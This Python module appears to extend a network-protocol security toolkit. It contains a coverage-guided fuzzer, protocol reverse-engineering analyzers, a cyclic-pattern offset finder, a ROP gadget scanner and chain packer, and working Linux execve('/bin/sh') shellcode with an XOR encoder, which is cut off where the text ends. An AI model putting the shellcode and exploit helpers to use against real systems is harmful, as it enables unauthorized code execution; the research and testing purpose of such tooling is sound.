#!/usr/bin/env python3
"""
netproto_advanced.py — Advanced Security Research Toolkit
Extension to netproto_exploit_toolkit.py and netproto_protocol_modules.py

Based on: "Attacking Network Protocols" by James Forshaw (No Starch Press)

Modules:
  1. CoverageGuidedFuzzer   — greybox-style feedback-driven mutation fuzzing
  2. Protocol Recon Tools   — entropy analysis, field boundary detection, capture diff
  3. Exploit Dev Helpers    — cyclic patterns, ROP gadget scanner, shellcode, builder
  4. BugBountyReport        — CVSS v3.1 scoring, CWE mapping, markdown/JSON output

AUTHORIZED USE ONLY.
Ethical security research, bug bounty programs, and authorized penetration tests only.
"""

import math
import struct
import os
import random
import time
import socket
import logging
import json
import re
from collections import defaultdict
from dataclasses import dataclass, field
from typing import Optional, List, Dict, Tuple, Any, Callable
from pathlib import Path

try:
    from netproto_exploit_toolkit import (
        NetClient, FuzzSession, Finding, VulnClass,
        _make_crash_finding, _analyze_response, _print_progress,
    )
    _BASE_AVAILABLE = True
except ImportError:
    _BASE_AVAILABLE = False
    logging.warning("netproto_exploit_toolkit not found; some features disabled")

try:
    from netproto_protocol_modules import Packet, FieldAwareFuzzer
    _MODULES_AVAILABLE = True
except ImportError:
    _MODULES_AVAILABLE = False


# ─────────────────────────────────────────────────────────────────────────────
# 1. COVERAGE-GUIDED FUZZER
# ─────────────────────────────────────────────────────────────────────────────

@dataclass(frozen=True)
class CoverageSignature:
    """
    Observable proxy for server-side code coverage in black-box network fuzzing.

    Without instrumentation we can't read branch counters, but observable
    response signals are a reliable proxy: two packets that produce different
    (size, latency, error-set, status) tuples almost certainly exercised
    different server code paths.

    This is the black-box equivalent of AFL's edge-coverage bitmap.
    """
    size_bucket: int        # floor(response_len / 16)  — groups similar sizes
    latency_bucket: int     # floor(latency_ms / 50)    — 50 ms timing buckets
    error_tags: frozenset   # error-keyword fingerprint from response body
    status: str             # "crash" | "timeout" | "error" | "success"

    _ERROR_KEYWORDS = [
        b"error", b"exception", b"traceback", b"segfault", b"invalid",
        b"denied", b"overflow", b"fatal", b"panic", b"null", b"undefined",
        b"assertion", b"abort", b"sigsegv", b"heap",
    ]

    @classmethod
    def _tags(cls, data: bytes) -> frozenset:
        lower = data.lower()
        return frozenset(kw.decode() for kw in cls._ERROR_KEYWORDS if kw in lower)

    @classmethod
    def from_response(
        cls, response: Optional[bytes], latency_ms: float
    ) -> "CoverageSignature":
        if response is None:
            return cls(0, int(latency_ms / 50), frozenset(), "crash")
        if len(response) == 0:
            return cls(0, int(latency_ms / 50), frozenset(), "timeout")
        tags = cls._tags(response)
        return cls(
            size_bucket=len(response) // 16,
            latency_bucket=int(latency_ms / 50),
            error_tags=tags,
            status="error" if tags else "success",
        )


class CoverageGuidedFuzzer:
    """
    Greybox-style coverage-guided network fuzzer. (Ch10)

    Simplified AFL algorithm adapted for black-box TCP targets:
      1. Baseline: send all seed inputs, record their CoverageSignatures
      2. Mutate: for each seed, generate mutations and send them
      3. Triage: if a mutation produces a NEW signature → "interesting"
                 → add to corpus, prefer for future mutation
      4. Repeat until max_iterations reached

    Mutations are pure byte-level: bit flip, byte insert/delete,
    chunk replace, and boundary value injection. The corpus ensures
    that each "interesting" input is re-used as a seed — driving the
    fuzzer toward unexplored code paths instead of thrashing the same
    input space.

    Advantage over FieldAwareFuzzer: no Packet DSL needed; works on any
    binary protocol immediately after seed capture.
    Advantage over RandomFuzzer: explores the response space systematically.
    """

    # Boundary values injected as chunks during mutation
    _BOUNDARY_CHUNKS = [
        b"\x00", b"\xff", b"\x7f\xff", b"\x80\x00",
        b"\xff\xff", b"\x00\x00\x00\x00", b"\xff\xff\xff\xff",
        b"\x00\x00\x00\x00\x00\x00\x00\x00",
        b"\xff\xff\xff\xff\xff\xff\xff\xff",
    ]

    def __init__(
        self,
        client: "NetClient",
        seeds: List[bytes],
        max_corpus_size: int = 500,
    ):
        self.client = client
        self._corpus: List[bytes] = list(seeds)
        self._seen: set = set()
        self._max_corpus = max_corpus_size
        self._novel_count = 0
        self._total_sent = 0

    # ── Mutation operators ────────────────────────────────────────────────────

    @staticmethod
    def _bit_flip(data: bytes) -> bytes:
        b = bytearray(data)
        pos = random.randrange(len(b))
        b[pos] ^= 1 << random.randrange(8)
        return bytes(b)

    @staticmethod
    def _byte_insert(data: bytes) -> bytes:
        pos = random.randrange(len(data) + 1)
        return data[:pos] + bytes([random.randint(0, 255)]) + data[pos:]

    @staticmethod
    def _byte_delete(data: bytes) -> bytes:
        if len(data) <= 1:
            return data
        pos = random.randrange(len(data))
        return data[:pos] + data[pos + 1:]

    @staticmethod
    def _chunk_replace(data: bytes) -> bytes:
        if len(data) < 2:
            return data
        start = random.randrange(len(data) - 1)
        end = min(start + random.randint(1, min(32, len(data) - start)), len(data))
        return data[:start] + os.urandom(end - start) + data[end:]

    @classmethod
    def _boundary_insert(cls, data: bytes) -> bytes:
        pos = random.randrange(len(data) + 1)
        chunk = random.choice(cls._BOUNDARY_CHUNKS)
        return data[:pos] + chunk + data[pos:]

    @staticmethod
    def _repeat_byte(data: bytes) -> bytes:
        if not data:
            return data
        pos = random.randrange(len(data))
        count = random.choice([2, 4, 8, 16, 64, 256])
        return data[:pos] + bytes([data[pos]]) * count + data[pos + 1:]

    def _mutate(self, data: bytes) -> bytes:
        ops = [
            self._bit_flip, self._byte_insert, self._byte_delete,
            self._chunk_replace, self._boundary_insert, self._repeat_byte,
        ]
        # Apply 1–3 operators stacked for more interesting mutations
        n_ops = random.choices([1, 2, 3], weights=[0.6, 0.3, 0.1])[0]
        result = data
        for _ in range(n_ops):
            result = random.choice(ops)(result)
        return result

    # ── Core loop ─────────────────────────────────────────────────────────────

    def _probe(self, payload: bytes) -> Tuple[Optional[bytes], float]:
        t0 = time.monotonic()
        resp = self.client.send_and_receive(payload)
        return resp, (time.monotonic() - t0) * 1000.0

    def run(
        self,
        session: "FuzzSession",
        max_iterations: int = 2000,
        mutations_per_seed: int = 25,
        on_finding: Optional[Callable] = None,
    ) -> list:
        """
        Run the coverage-guided fuzzing loop.
        Returns list of Finding objects (crashes + info disclosures).
        """
        findings: list = []

        # Phase 1: baseline — characterise all seed inputs
        logging.info(f"[CovFuzz] Baselining {len(self._corpus)} seeds")
        for seed in list(self._corpus):
            resp, lat = self._probe(seed)
            self._seen.add(CoverageSignature.from_response(resp, lat))
            session.total_cases += 1
            if resp is None:
                session.crashes += 1

        logging.info(
            f"[CovFuzz] Baseline complete — "
            f"{len(self._seen)} unique signatures from {len(self._corpus)} seeds"
        )

        # Phase 2: guided mutation loop
        iteration = 0
        while iteration < max_iterations:
            # Prefer recently added corpus entries (they found new coverage)
            recent = self._corpus[-min(50, len(self._corpus)):]
            seed = random.choice(recent)

            for _ in range(mutations_per_seed):
                if iteration >= max_iterations:
                    break
                iteration += 1
                self._total_sent += 1
                payload = self._mutate(seed)
                resp, lat = self._probe(payload)
                sig = CoverageSignature.from_response(resp, lat)
                session.total_cases += 1

                if sig not in self._seen:
                    self._seen.add(sig)
                    self._novel_count += 1
                    if len(self._corpus) < self._max_corpus:
                        self._corpus.append(payload)
                    logging.info(
                        f"[CovFuzz] Novel sig #{self._novel_count} "
                        f"iter={iteration}: {sig.status} "
                        f"size≈{sig.size_bucket * 16}B "
                        f"lat≈{sig.latency_bucket * 50}ms "
                        f"errors={sig.error_tags or '{}'}"
                    )

                # Crash detection
                if resp is None:
                    session.crashes += 1
                    if _BASE_AVAILABLE:
                        f = _make_crash_finding(
                            self.client, payload, b"",
                            f"CovFuzz crash at iteration {iteration} "
                            f"(corpus_size={len(self._corpus)})",
                            VulnClass.MEMORY_CORRUPTION,
                        )
                        findings.append(f)
                        session.findings.append(f)
                        if on_finding:
                            on_finding(f)
                    time.sleep(1.0)

                # Info-leak / error detection
                elif resp and _BASE_AVAILABLE:
                    f = _analyze_response(self.client, payload, resp)
                    if f:
                        f.description = (
                            f"[CovFuzz iter={iteration} "
                            f"sig={sig.status}] " + f.description
                        )
                        findings.append(f)
                        session.findings.append(f)
                        if on_finding:
                            on_finding(f)

                if iteration % 250 == 0:
                    logging.info(
                        f"[CovFuzz] iter={iteration}/{max_iterations}  "
                        f"corpus={len(self._corpus)}  "
                        f"novel_sigs={self._novel_count}  "
                        f"crashes={session.crashes}  "
                        f"findings={len(findings)}"
                    )

        logging.info(
            f"[CovFuzz] Done — {iteration} iterations  "
            f"corpus={len(self._corpus)}  "
            f"novel_sigs={self._novel_count}  "
            f"crashes={session.crashes}  "
            f"findings={len(findings)}"
        )
        return findings

    @property
    def corpus(self) -> List[bytes]:
        return list(self._corpus)

    @property
    def coverage_count(self) -> int:
        """Number of unique coverage signatures observed."""
        return len(self._seen)

    def coverage_summary(self) -> str:
        statuses = defaultdict(int)
        for sig in self._seen:
            statuses[sig.status] += 1
        return (
            f"Coverage: {len(self._seen)} unique signatures — "
            + ", ".join(f"{k}={v}" for k, v in sorted(statuses.items()))
        )


# ─────────────────────────────────────────────────────────────────────────────
# 2. PROTOCOL RECON TOOLS
# ─────────────────────────────────────────────────────────────────────────────

class EntropyAnalyzer:
    """
    Per-position Shannon entropy analysis of a packet corpus.

    Low entropy at position i  → byte is mostly constant across all packets
                               → likely: magic bytes, version, fixed header field
    High entropy at position i → byte varies widely
                               → likely: payload data, session ID, timestamp, length

    Use case: point EntropyAnalyzer at PortForwardProxy seed files before
    writing Packet DSL definitions. The entropy map tells you where the
    fixed fields are vs the dynamic ones.
    """

    def __init__(self, corpus: List[bytes]):
        self.corpus = [p for p in corpus if p]
        self._max_len = max((len(p) for p in self.corpus), default=0)

    @staticmethod
    def _shannon(counts: Dict[int, int], total: int) -> float:
        if total == 0:
            return 0.0
        h = 0.0
        for c in counts.values():
            if c > 0:
                p = c / total
                h -= p * math.log2(p)
        return h

    def per_position(self) -> Dict[int, float]:
        """Return {byte_position: shannon_entropy_0_to_8} for all positions."""
        result: Dict[int, float] = {}
        for pos in range(self._max_len):
            counts: Dict[int, int] = defaultdict(int)
            total = 0
            for pkt in self.corpus:
                if pos < len(pkt):
                    counts[pkt[pos]] += 1
                    total += 1
            result[pos] = self._shannon(dict(counts), total)
        return result

    def fixed_regions(self, threshold: float = 0.5) -> List[Tuple[int, int]]:
        """Contiguous byte ranges with entropy < threshold (likely fixed fields)."""
        entropy = self.per_position()
        regions, start = [], None
        for pos in range(self._max_len):
            if entropy.get(pos, 8.0) < threshold:
                if start is None:
                    start = pos
            else:
                if start is not None:
                    regions.append((start, pos))
                    start = None
        if start is not None:
            regions.append((start, self._max_len))
        return regions

    def variable_regions(self, threshold: float = 4.0) -> List[Tuple[int, int]]:
        """Contiguous ranges with entropy > threshold (dynamic / payload data)."""
        entropy = self.per_position()
        regions, start = [], None
        for pos in range(self._max_len):
            if entropy.get(pos, 0.0) > threshold:
                if start is None:
                    start = pos
            else:
                if start is not None:
                    regions.append((start, pos))
                    start = None
        if start is not None:
            regions.append((start, self._max_len))
        return regions

    def summary(self) -> str:
        entropy = self.per_position()
        lines = [
            f"Corpus: {len(self.corpus)} packets  max_len={self._max_len}",
            "",
            "  Pos  Entropy  Class     Sample values",
            "  ---  -------  --------  -------------",
        ]
        for pos in range(min(self._max_len, 80)):
            e = entropy.get(pos, 0.0)
            cls = (
                "FIXED   " if e < 0.5 else
                "LOW     " if e < 2.0 else
                "MEDIUM  " if e < 4.0 else
                "HIGH    "
            )
            vals = sorted(set(p[pos] for p in self.corpus if pos < len(p)))
            sample = ", ".join(f"0x{v:02X}" for v in vals[:5])
            if len(vals) > 5:
                sample += f"... ({len(vals)} total)"
            lines.append(f"  {pos:3d}  {e:7.3f}  {cls}  [{sample}]")
        if self._max_len > 80:
            lines.append(f"  ... ({self._max_len - 80} more positions)")
        return "\n".join(lines)


class FieldBoundaryDetector:
    """
    Detect likely field boundaries in an unknown binary protocol corpus.

    Three signals combined:
      1. Transition spikes — positions where consecutive packets frequently differ
         (resets at field boundaries because each field has its own variation pattern)
      2. NUL terminators — high NUL frequency at position N → field ends at N,
         new field starts at N+1 (Ch3: Terminated Data)
      3. Entropy jumps — sharp transitions between low and high entropy
         (header → payload boundary, or one field type → another)

    Output is a candidate Packet DSL definition (Python code) ready to refine.
    """

    def __init__(self, corpus: List[bytes]):
        self.corpus = [p for p in corpus if p]
        self._max_len = max((len(p) for p in self.corpus), default=0)

    def _transition_counts(self) -> Dict[int, int]:
        counts: Dict[int, int] = defaultdict(int)
        for i in range(len(self.corpus) - 1):
            a, b = self.corpus[i], self.corpus[i + 1]
            for pos in range(min(len(a), len(b))):
                if a[pos] != b[pos]:
                    counts[pos] += 1
        return dict(counts)

    def _nul_freq(self) -> Dict[int, float]:
        result: Dict[int, float] = {}
        for pos in range(self._max_len):
            nuls = sum(1 for p in self.corpus if pos < len(p) and p[pos] == 0)
            if nuls > 0:
                result[pos] = nuls / len(self.corpus)
        return result

    def detect(self) -> List[int]:
        """Return sorted list of likely field boundary byte positions."""
        transitions = self._transition_counts()
        nuls = self._nul_freq()
        ea = EntropyAnalyzer(self.corpus)
        entropy = ea.per_position()
        boundaries: set = set()

        # Signal 1: local maxima in transition count histogram
        for pos in range(1, self._max_len - 1):
            t  = transitions.get(pos,     0)
            tl = transitions.get(pos - 1, 0)
            tr = transitions.get(pos + 1, 0)
            if t > tl and t > tr and t > 1:
                boundaries.add(pos)

        # Signal 2: NUL terminators
        for pos, freq in nuls.items():
            if freq > 0.5 and pos + 1 < self._max_len:
                boundaries.add(pos + 1)

        # Signal 3: entropy jumps (|E[i] - E[i-1]| > 2.5)
        for pos in range(1, self._max_len - 1):
            jump = abs(entropy.get(pos, 0.0) - entropy.get(pos - 1, 0.0))
            if jump > 2.5:
                boundaries.add(pos)

        return sorted(boundaries)

    def suggest_packet(self, name: str = "UnknownProto") -> str:
        """
        Generate a skeleton Packet DSL definition from detected boundaries.
        Returns Python source code — copy, annotate, and tune to match the protocol.
        """
        boundaries = [0] + self.detect() + [self._max_len]
        ea = EntropyAnalyzer(self.corpus)
        entropy = ea.per_position()
        nuls = self._nul_freq()

        lines = [
            f"# Auto-generated by FieldBoundaryDetector — REVIEW AND ANNOTATE",
            f"# Corpus: {len(self.corpus)} packets",
            f"from netproto_protocol_modules import (",
            f"    Packet, U8, U16BE, U16LE, U32BE, U32LE,",
            f"    NulStrField, LenPrefixStrField, RawField,",
            f")",
            f"",
            f"{name}_pkt = Packet(",
            f'    "{name}",',
        ]

        for i in range(len(boundaries) - 1):
            start, end = boundaries[i], boundaries[i + 1]
            size = end - start
            avg_e = (
                sum(entropy.get(p, 0.0) for p in range(start, end)) / size
                if size else 0.0
            )
            sample = b""
            if self.corpus:
                pkt = self.corpus[0]
                sample = pkt[start:end] if start < len(pkt) else b""

            comment = f"  # offset {start}, size {size}, entropy={avg_e:.2f}"

            if size == 1:
                val = f"0x{sample[0]:02X}" if sample else "0"
                lines.append(f'    U8("f_{start:03d}", {val}),{comment}')
            elif size == 2:
                if avg_e < 1.0 and len(sample) >= 2:
                    v = struct.unpack(">H", sample[:2])[0]
                    lines.append(f'    U16BE("f_{start:03d}", 0x{v:04X}),{comment} [FIXED]')
                else:
                    lines.append(f'    U16BE("f_{start:03d}"),{comment}')
            elif size == 4:
                if avg_e < 1.0 and len(sample) >= 4:
                    v = struct.unpack(">I", sample[:4])[0]
                    lines.append(f'    U32BE("f_{start:03d}", 0x{v:08X}),{comment} [FIXED]')
                else:
                    lines.append(f'    U32BE("f_{start:03d}"),{comment}')
            else:
                if nuls.get(end - 1, 0) > 0.5 and avg_e > 2.0:
                    lines.append(f'    NulStrField("f_{start:03d}"),{comment} [NUL-TERM]')
                elif avg_e < 0.5:
                    lines.append(
                        f'    RawField("f_{start:03d}", {size}, {sample!r}),'
                        f'{comment} [FIXED]'
                    )
                else:
                    lines.append(
                        f'    RawField("f_{start:03d}", {size}),{comment}'
                    )

        lines.append(")")
        return "\n".join(lines)


class CaptureDiff:
    """
    Compare and classify byte positions across a packet corpus.

    Identifies:
      - Fixed bytes (same in all packets — magic, version, command IDs)
      - Low-variance bytes (few distinct values — flag fields, opcodes)
      - High-variance bytes (many distinct values — sequence numbers, payloads)
      - Length fields (value correlates with packet length — Ch3: Length-Prefixed)
    """

    @staticmethod
    def diff(a: bytes, b: bytes) -> List[Dict]:
        """Return list of differing byte positions between two packets."""
        result = []
        for i in range(min(len(a), len(b))):
            if a[i] != b[i]:
                result.append({"pos": i, "a": f"0x{a[i]:02X}", "b": f"0x{b[i]:02X}"})
        if len(a) != len(b):
            result.append({
                "pos": "len", "a": len(a), "b": len(b),
                "note": "packet length differs",
            })
        return result

    @staticmethod
    def classify(corpus: List[bytes]) -> Dict[int, str]:
        """
        Classify each byte position across the full corpus.
        Returns {position: "fixed" | "low_var" | "high_var"}.
        """
        if len(corpus) < 2:
            return {}
        max_len = max(len(p) for p in corpus)
        result: Dict[int, str] = {}
        for pos in range(max_len):
            vals = set(p[pos] for p in corpus if pos < len(p))
            if len(vals) == 1:
                result[pos] = "fixed"
            elif len(vals) <= 4:
                result[pos] = "low_var"
            else:
                result[pos] = "high_var"
        return result

    @staticmethod
    def find_length_fields(corpus: List[bytes]) -> List[Dict]:
        """
        Find byte positions whose value ≈ total packet length ± constant_offset.
        These are length fields that can be fuzzed to trigger heap overflows
        or buffer under-reads. (Ch3: Length-Prefixed Data)
        """
        if len(corpus) < 3:
            return []
        max_len = max(len(p) for p in corpus)
        candidates = []
        for pos in range(max_len):
            for fmt, size in [("B", 1), (">H", 2), (">I", 4)]:
                fsize = struct.calcsize(fmt)
                vals = []
                for pkt in corpus:
                    if pos + fsize <= len(pkt):
                        try:
                            v = struct.unpack(fmt, pkt[pos:pos + fsize])[0]
                            vals.append((v, len(pkt)))
                        except struct.error:
                            pass
                if len(vals) < 3:
                    continue
                offsets = [plen - v for v, plen in vals]
                if len(set(offsets)) == 1:
                    candidates.append({
                        "pos": pos,
                        "fmt": fmt,
                        "offset": offsets[0],
                        "note": f"length_field: value = packet_len - {offsets[0]}",
                    })
        return candidates

    @classmethod
    def full_report(cls, corpus: List[bytes]) -> str:
        classification = cls.classify(corpus)
        length_fields = cls.find_length_fields(corpus)
        fixed_bytes = {p: v for p, v in classification.items() if v == "fixed"}
        variable = {p for p, v in classification.items() if v == "high_var"}

        lines = [
            f"Capture Diff Report — {len(corpus)} packets",
            "",
            f"  Fixed positions  : {len(fixed_bytes)}",
            f"  Low-var positions: {sum(1 for v in classification.values() if v=='low_var')}",
            f"  High-var positions: {len(variable)}",
            f"  Likely length fields: {len(length_fields)}",
            "",
        ]
        if length_fields:
            lines.append("  Length fields detected:")
            for lf in length_fields:
                lines.append(f"    pos={lf['pos']} fmt={lf['fmt']} → {lf['note']}")
            lines.append("")
        if fixed_bytes:
            lines.append("  Fixed bytes (first 16):")
            sample = dict(list(fixed_bytes.items())[:16])
            for pos, _ in sorted(sample.items()):
                vals = [p[pos] for p in corpus if pos < len(p)]
                lines.append(f"    pos {pos:3d} = 0x{vals[0]:02X}")
        return "\n".join(lines)


# ─────────────────────────────────────────────────────────────────────────────
# 3. EXPLOIT DEVELOPMENT HELPERS
# ─────────────────────────────────────────────────────────────────────────────

class CyclicPattern:
    """
    De Bruijn sequence for precise stack/heap overflow offset discovery. (Ch10)

    Classic workflow:
      1. gen = CyclicPattern.generate(2048)   # send as overflow payload
      2. Crash: debugger shows RIP = 0x6161616261616163
      3. off = CyclicPattern.find_offset_int(gen, 0x6161616261616163)
      4. off is the exact byte offset from the start of the buffer to RIP
    """

    _CHARS = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"

    @classmethod
    def generate(cls, length: int, n: int = 4) -> bytes:
        """Generate a De Bruijn sequence of given length with n-gram width."""
        k = len(cls._CHARS)
        sequence = bytearray()

        def _db(t: int, p: int, a: List[int]) -> None:
            if len(sequence) >= length:
                return
            if t > n:
                # Emit a[1..p] when n is divisible by p
                if n % p == 0:
                    for idx in range(1, p + 1):
                        sequence.append(cls._CHARS[a[idx]])
                        if len(sequence) >= length:
                            return
            else:
                a[t] = a[t - p]
                _db(t + 1, p, a)
                for j in range(a[t - p] + 1, k):
                    if len(sequence) >= length:
                        return
                    a[t] = j
                    _db(t + 1, t, a)

        a = [0] * (n + 1)
        _db(1, 1, a)

        # The De Bruijn sequence for n=4, k=62 is 62^4 = 14M bytes — far more than
        # any realistic offset. If somehow shorter, cycle to fill.
        buf = bytearray(sequence[:length])
        while len(buf) < length:
            buf.extend(sequence[:length - len(buf)])
        return bytes(buf[:length])

    @classmethod
    def find_offset(cls, pattern: bytes, value: bytes) -> int:
        """
        Find byte offset of `value` in `pattern`.
        Returns -1 if not found.  Tries both orientations.
        """
        idx = pattern.find(value)
        if idx != -1:
            return idx
        idx = pattern.find(value[::-1])
        return idx

    @classmethod
    def find_offset_int(cls, pattern: bytes, register_value: int,
                        bits: int = 64) -> int:
        """
        Find offset given a register value read from a debugger (e.g. 0x6161616261616163).
        Tries both little-endian and big-endian interpretations.
        Returns -1 if not found.
        """
        size = bits // 8
        try:
            le = struct.pack(f"<{'Q' if bits==64 else 'I'}", register_value & ((1<<bits)-1))
            be = struct.pack(f">{'Q' if bits==64 else 'I'}", register_value & ((1<<bits)-1))
        except struct.error:
            return -1
        for packed in (le, be):
            idx = pattern.find(packed)
            if idx != -1:
                return idx
        # Try 4-byte window (in case upper bytes were zeroed)
        for packed in (le[:4], be[:4], le[4:], be[4:]):
            idx = pattern.find(packed)
            if idx != -1:
                return idx
        return -1


# ── ROP Gadget Scanner ────────────────────────────────────────────────────────

@dataclass
class ROPGadget:
    offset: int
    mnemonic: str
    raw: bytes

    def __str__(self) -> str:
        return f"0x{self.offset:016x}  {self.mnemonic:<36}  ({self.raw.hex()})"


class ROPGadgetScanner:
    """
    Scan a binary or memory dump for useful ROP/JOP gadgets.

    Uses a curated pattern dictionary for common x86-64 gadgets.
    If the 'capstone' Python package is installed, falls back to full
    linear-sweep disassembly for comprehensive coverage.

    AUTHORIZED USE ONLY — binary analysis of software you own or have
    permission to test.
    """

    # (bytes_pattern, human-readable mnemonic)
    _PATTERNS: List[Tuple[bytes, str]] = [
        # ret variants
        (b"\xc3",                       "ret"),
        (b"\xcb",                       "retf"),
        (b"\xc2\x00\x00",              "ret 0"),
        # pop reg ; ret  (x86-64 System V regs in call-order)
        (b"\x5f\xc3",                   "pop rdi ; ret"),
        (b"\x5e\xc3",                   "pop rsi ; ret"),
        (b"\x5a\xc3",                   "pop rdx ; ret"),
        (b"\x59\xc3",                   "pop rcx ; ret"),
        (b"\x41\x58\xc3",               "pop r8 ; ret"),
        (b"\x41\x59\xc3",               "pop r9 ; ret"),
        (b"\x58\xc3",                   "pop rax ; ret"),
        (b"\x5b\xc3",                   "pop rbx ; ret"),
        (b"\x5d\xc3",                   "pop rbp ; ret"),
        (b"\x41\x5c\xc3",               "pop r12 ; ret"),
        (b"\x41\x5d\xc3",               "pop r13 ; ret"),
        (b"\x41\x5e\xc3",               "pop r14 ; ret"),
        (b"\x41\x5f\xc3",               "pop r15 ; ret"),
        # xor reg,reg ; ret  (zero a register)
        (b"\x48\x31\xc0\xc3",           "xor rax, rax ; ret"),
        (b"\x48\x31\xff\xc3",           "xor rdi, rdi ; ret"),
        (b"\x48\x31\xf6\xc3",           "xor rsi, rsi ; ret"),
        (b"\x48\x31\xd2\xc3",           "xor rdx, rdx ; ret"),
        (b"\x48\x31\xc9\xc3",           "xor rcx, rcx ; ret"),
        # mov ; ret
        (b"\x48\x89\xc7\xc3",           "mov rdi, rax ; ret"),
        (b"\x48\x89\xf7\xc3",           "mov rdi, rsi ; ret"),
        (b"\x48\x89\xfe\xc3",           "mov rsi, rdi ; ret"),
        (b"\x48\x89\xf8\xc3",           "mov rax, rdi ; ret"),
        (b"\x48\x89\xd6\xc3",           "mov rsi, rdx ; ret"),
        # syscall / int
        (b"\x0f\x05",                    "syscall"),
        (b"\x0f\x05\xc3",               "syscall ; ret"),
        (b"\xcd\x80",                    "int 0x80"),
        # jmp/call reg (JOP / ret2reg)
        (b"\xff\xe0",                    "jmp rax"),
        (b"\xff\xe4",                    "jmp rsp"),
        (b"\xff\xe6",                    "jmp rsi"),
        (b"\xff\xe7",                    "jmp rdi"),
        (b"\xff\xd0",                    "call rax"),
        (b"\xff\xd4",                    "call rsp"),
        (b"\xff\xd7",                    "call rdi"),
        # nop ; ret
        (b"\x90\xc3",                    "nop ; ret"),
        (b"\x90\x90\xc3",               "nop ; nop ; ret"),
        # leave ; ret  (common frame teardown)
        (b"\xc9\xc3",                    "leave ; ret"),
        # add rsp, N ; ret  (stack pivot)
        (b"\x48\x83\xc4\x08\xc3",       "add rsp, 8 ; ret"),
        (b"\x48\x83\xc4\x10\xc3",       "add rsp, 16 ; ret"),
        (b"\x48\x83\xc4\x18\xc3",       "add rsp, 24 ; ret"),
        (b"\x48\x83\xc4\x20\xc3",       "add rsp, 32 ; ret"),
        (b"\x48\x83\xc4\x28\xc3",       "add rsp, 40 ; ret"),
        (b"\x48\x83\xc4\x38\xc3",       "add rsp, 56 ; ret"),
        (b"\x48\x83\xc4\x40\xc3",       "add rsp, 64 ; ret"),
        # sub rsp ; ret  (extend stack)
        (b"\x48\x83\xec\x08\xc3",       "sub rsp, 8 ; ret"),
        # push ; pop ; ret  (register transfer)
        (b"\x54\x5f\xc3",               "push rsp ; pop rdi ; ret"),
        (b"\x54\x5e\xc3",               "push rsp ; pop rsi ; ret"),
    ]

    def __init__(self, data: bytes, base_addr: int = 0):
        self.data = data
        self.base = base_addr

    @classmethod
    def from_file(cls, path: str, base_addr: int = 0) -> "ROPGadgetScanner":
        """Load binary from file path."""
        return cls(Path(path).read_bytes(), base_addr)

    def scan(self) -> List[ROPGadget]:
        """
        Scan for all known gadget patterns.
        If capstone is installed, also runs a full linear-sweep disassembly
        to find gadgets not in the pattern table.
        Returns sorted list of ROPGadget objects.
        """
        found: List[ROPGadget] = []
        seen_offsets: set = set()

        # Pattern scan
        for pattern, mnemonic in self._PATTERNS:
            offset = 0
            while True:
                idx = self.data.find(pattern, offset)
                if idx == -1:
                    break
                addr = self.base + idx
                if addr not in seen_offsets:
                    seen_offsets.add(addr)
                    found.append(ROPGadget(offset=addr, mnemonic=mnemonic, raw=pattern))
                offset = idx + 1

        # Full disassembly via capstone (optional, much more thorough)
        try:
            import capstone
            md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64)
            md.detail = False
            for i in range(len(self.data)):
                if self.data[i] in (0xc3, 0xcb):
                    for lookback in range(1, 12):
                        start = i - lookback
                        if start < 0:
                            continue
                        chunk = self.data[start:i + 1]
                        try:
                            instrs = list(md.disasm(chunk, self.base + start))
                        except Exception:
                            continue
                        if not instrs:
                            continue
                        last = instrs[-1]
                        if last.mnemonic not in ("ret", "retf"):
                            continue
                        reassembled = b"".join(ins.bytes for ins in instrs)
                        if reassembled != chunk:
                            continue
                        mnem = " ; ".join(
                            f"{ins.mnemonic} {ins.op_str}".strip()
                            for ins in instrs
                        )
                        addr = self.base + start
                        if addr not in seen_offsets:
                            seen_offsets.add(addr)
                            found.append(ROPGadget(offset=addr, mnemonic=mnem, raw=chunk))
            logging.info(f"[ROP] capstone scan complete")
        except ImportError:
            logging.debug("[ROP] capstone not installed; using pattern table only")

        found.sort(key=lambda g: g.offset)
        return found

    def find(self, substring: str) -> List[ROPGadget]:
        """Return gadgets whose mnemonic contains the given substring."""
        s = substring.lower()
        return [g for g in self.scan() if s in g.mnemonic.lower()]

    def chain(self, *addresses: int) -> bytes:
        """Pack gadget addresses as little-endian 64-bit values for a ROP chain."""
        return b"".join(struct.pack("<Q", addr) for addr in addresses)

    def dump(self, limit: int = 50) -> str:
        gadgets = self.scan()[:limit]
        lines = [f"ROP Gadgets ({len(gadgets)} shown / {len(self.scan())} total):"]
        for g in gadgets:
            lines.append(f"  {g}")
        return "\n".join(lines)


# ── Shellcode helpers ─────────────────────────────────────────────────────────

class ShellcodeHelper:
    """
    Common shellcode payloads and encoders for exploit development. (Ch10)
    AUTHORIZED USE ONLY — use only on systems you own or have explicit
    written authorization to test.
    """

    # x86-64 Linux execve("/bin/sh", NULL, NULL) — 23 bytes, null-free
    EXECVE_SH_X64 = (
        b"\x31\xf6"                          # xor esi, esi
        b"\x48\xbb\x2f\x62\x69\x6e"         # mov rbx, '/bin'
        b"\x2f\x2f\x73\x68"                 # '/sh'
        b"\x56"                              # push rsi
        b"\x53"                              # push rbx
        b"\x54"                              # push rsp
        b"\x5f"                              # pop rdi
        b"\x6a\x3b"                          # push 59 (execve)
        b"\x58"                              # pop rax
        b"\x31\xd2"                          # xor edx, edx
        b"\x0f\x05"                          # syscall
    )

    # x86 32-bit Linux execve("/bin/sh")
    EXECVE_SH_X86 = (
        b"\x31\xc0"                          # xor eax, eax
        b"\x50"                              # push eax
        b"\x68\x2f\x2f\x73\x68"             # push '//sh'
        b"\x68\x2f\x62\x69\x6e"             # push '/bin'
        b"\x89\xe3"                          # mov ebx, esp
        b"\x50"                              # push eax
        b"\x53"                              # push ebx
        b"\x89\xe1"                          # mov ecx, esp
        b"\xb0\x0b"                          # mov al, 11 (execve)
        b"\xcd\x80"                          # int 0x80
    )

    @staticmethod
    def xor_encode(shellcode: bytes, key: int = 0xAA) -> Tuple[bytes, bytes]:
        """
        XOR-encode shellcode to eliminate bad bytes (e.g. NUL bytes).
        Returns (full_payload_with_decoder_stub, encoded_bytes_only).

        The x86-64 decoder stub decodes in-place before jumping to the shellcode.
        Key choice: pick a byte not in the bad_bytes set for your target.
        """
        key = key & 0xFF
        encoded = bytes(b ^ key for b in shellcode)
        n = len(encoded)

        # x86-64 XOR decoder stub (works without NUL if key != 0x00)
        stub = (
            b"\xeb\x10"                      # jmp short +16 (to call_label)
            # decode_loop:
